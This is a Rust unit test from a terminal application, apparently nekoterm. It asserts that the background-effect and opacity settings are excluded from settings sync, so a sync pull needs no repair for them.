    fn a_sync_pull_cannot_bring_a_backdrop_so_it_needs_no_repair_for_one() {
        // The repair above is for a material that arrives without an opacity. The backdrop is
        // not on the exchange list, so sync never writes it; the shortcut-approval clean-up is
        // the part a pull needs, and it runs after an unattended pull and a manual apply.
        assert!(!nekoterm_store::settings::is_exchanged(
            crate::bg_effect::EFFECT_KEY
        ));
        assert!(!nekoterm_store::settings::is_exchanged(
            crate::bg_effect::OPACITY_KEY
        ));
    }
}
